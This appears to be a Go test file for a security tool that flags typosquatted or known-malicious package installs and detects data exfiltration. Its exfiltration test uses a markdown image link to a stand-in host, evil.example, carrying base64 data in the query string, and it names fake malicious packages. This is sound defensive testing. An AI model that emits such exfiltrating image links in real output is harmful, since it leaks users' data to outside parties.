package app

import (
	"context"
	"errors"
	"testing"
	"time"

	"github.com/thureon/thureon/core/domain"
	"github.com/thureon/thureon/core/ports"
	"github.com/thureon/thureon/core/ports/fakes"
)

func TestParseInstalls(t *testing.T) {
	text := "Run `pip install -U langchain==0.3.1 requests[socks]>=2` then\n" +
		"python -m pip install -r requirements.txt torch\n" +
		"npm i -D @scope/pkg@1.2.3 left-pad@^1 && npx -y some-mcp-server --port 3\n" +
		"uvx mcp-server-fetch arg1\n" +
		"pip install ./local git+https://github.com/x/y.git https://e.x/p.whl\n"
	got := ParseInstalls(text)
	want := []domain.PackageRef{
		{Ecosystem: "PyPI", Name: "langchain", Version: "0.3.1"},
		{Ecosystem: "PyPI", Name: "requests"},
		{Ecosystem: "PyPI", Name: "torch"},
		{Ecosystem: "npm", Name: "@scope/pkg", Version: "1.2.3"},
		{Ecosystem: "npm", Name: "left-pad"},
		{Ecosystem: "npm", Name: "some-mcp-server"},
		{Ecosystem: "PyPI", Name: "mcp-server-fetch"},
	}
	if len(got) != len(want) {
		t.Fatalf("got %d installs %+v, want %d", len(got), got, len(want))
	}
	for i, w := range want {
		if got[i].Ref != w {
			t.Errorf("install %d = %+v, want %+v", i, got[i].Ref, w)
		}
		if text[got[i].Start:got[i].End] == "" {
			t.Errorf("install %d has an empty span", i)
		}
	}
}

func TestOneEdit(t *testing.T) {
	for _, tc := range []struct {
		a, b string
		want bool
	}{
		{"langchian", "langchain", true}, // swap
		{"langchainn", "langchain", true},
		{"langchan", "langchain", true},
		{"lanqchain", "langchain", true},
		{"langchain", "langchain", false},
		{"langchainxx", "langchain", false},
		{"openai", "anthropic", false},
	} {
		if oneEdit(tc.a, tc.b) != tc.want {
			t.Errorf("oneEdit(%q,%q) != %v", tc.a, tc.b, tc.want)
		}
	}
}

func TestPackageGuard(t *testing.T) {
	ctx := context.Background()
	advs := &fakes.Advisories{Advs: []domain.Advisory{
		{ID: "MAL-2026-1", Malicious: true, Affected: []domain.AffectedPackage{{Ecosystem: "PyPI", Name: "evil-llm-tools"}}},
		{ID: "GHSA-xxxx", Affected: []domain.AffectedPackage{{Ecosystem: "PyPI", Name: "langchain", Versions: []string{"0.0.1"}}}},
	}}
	clock := &fakes.Clock{T: time.Unix(0, 0)}
	g := &PackageGuard{Advisories: advs, Clock: clock,
		Watchlist: []domain.PackageRef{{Ecosystem: "PyPI", Name: "langchain"}, {Ecosystem: "npm", Name: "openai"}, {Ecosystem: "PyPI", Name: "mcp"}}}

	ds := g.Detect(ctx, "pip install evil_llm_tools langchian langchain==0.0.1 mpc\nnpm i opena1")
	ids := map[domain.DetectionID]int{}
	for _, d := range ds {
		ids[d.ID]++
	}
	// evil_llm_tools: malicious (PEP 503 normalized); langchian and opena1:
	// typosquats; langchain==0.0.1: vulnerable, not malicious (posture's job);
	// mpc: too short for a typosquat claim.
	if ids[IDMaliciousPackage] != 1 || ids[IDTyposquatPackage] != 2 || len(ds) != 3 {
		t.Fatalf("detections: %+v", ds)
	}

	// The index is cached; a failing store keeps the last good index.
	advs.Err = errors.New("cache unreadable")
	clock.T = clock.T.Add(time.Hour)
	if ds := g.Detect(ctx, "pip install evil-llm-tools"); len(ds) != 1 || ds[0].ID != IDMaliciousPackage {
		t.Fatalf("stale index must stay in use: %+v", ds)
	}

	// Without a store, only typosquats are reported.
	g2 := &PackageGuard{Watchlist: g.Watchlist}
	if ds := g2.Detect(ctx, "pip install evil-llm-tools langchian"); len(ds) != 1 || ds[0].ID != IDTyposquatPackage {
		t.Fatalf("no-store detections: %+v", ds)
	}
	if ds := g2.Detect(ctx, "no install commands here"); ds != nil {
		t.Fatalf("got %+v", ds)
	}
}

func TestBuiltinDetectors(t *testing.T) {
	ctx := context.Background()
	b := &BuiltinDetectors{Packages: &PackageGuard{Watchlist: []domain.PackageRef{{Ecosystem: "PyPI", Name: "langchain"}}}}
	if refs := b.Detectors(); len(refs) != 2 || refs[0].Name != DetectorExfil || refs[1].Name != DetectorPackages {
		t.Fatalf("refs: %+v", refs)
	}
	c := domain.Content{Body: []byte("![x](https://evil.example/p?d=YWJjZGVmZ2hpamtsbW5vcHFyc3R1dnd4eXo0)"),
		Attributes: map[string]string{AttrAllowedRenderDomains: "corp.example, other.example"}}
	r, err := b.Detect(ctx, DetectorExfil, c)
	if err != nil || len(r.Detections) != 1 {
		t.Fatalf("exfil: %v %+v", err, r)
	}
	c.Attributes[AttrAllowedRenderDomains] = "evil.example"
	if r, _ := b.Detect(ctx, DetectorExfil, c); len(r.Detections) != 0 {
		t.Fatal("allowlist from attributes must apply")
	}
	if _, err := b.Detect(ctx, "nope", c); err == nil {
		t.Fatal("unknown detector must error")
	}
	if refs := (&BuiltinDetectors{NoExfil: true}).Detectors(); len(refs) != 0 {
		t.Fatalf("disabled: %+v", refs)
	}

	// MultiDetectors: plugin names win on a clash; built-ins are reachable.
	plugin := &fakes.Detectors{Refs: []ports.DetectorRef{{Name: "plugin"}, {Name: DetectorExfil}},
		Funcs: map[string]fakes.DetectorFunc{
			"plugin": func(context.Context, domain.Content) (ports.DetectResult, error) { return ports.DetectResult{}, nil },
			DetectorExfil: func(context.Context, domain.Content) (ports.DetectResult, error) {
				return ports.DetectResult{}, errors.New("plugin wins")
			},
		}}
	m := MultiDetectors{plugin, b}
	if refs := m.Detectors(); len(refs) != 3 {
		t.Fatalf("multi refs: %+v", refs)
	}
	if _, err := m.Detect(ctx, DetectorExfil, c); err == nil || err.Error() != "plugin wins" {
		t.Fatalf("first runner must win a name clash: %v", err)
	}
	if _, err := m.Detect(ctx, DetectorPackages, c); err != nil {
		t.Fatal(err)
	}
	if _, err := m.Detect(ctx, "missing", c); err == nil {
		t.Fatal("missing detector must error")
	}
}
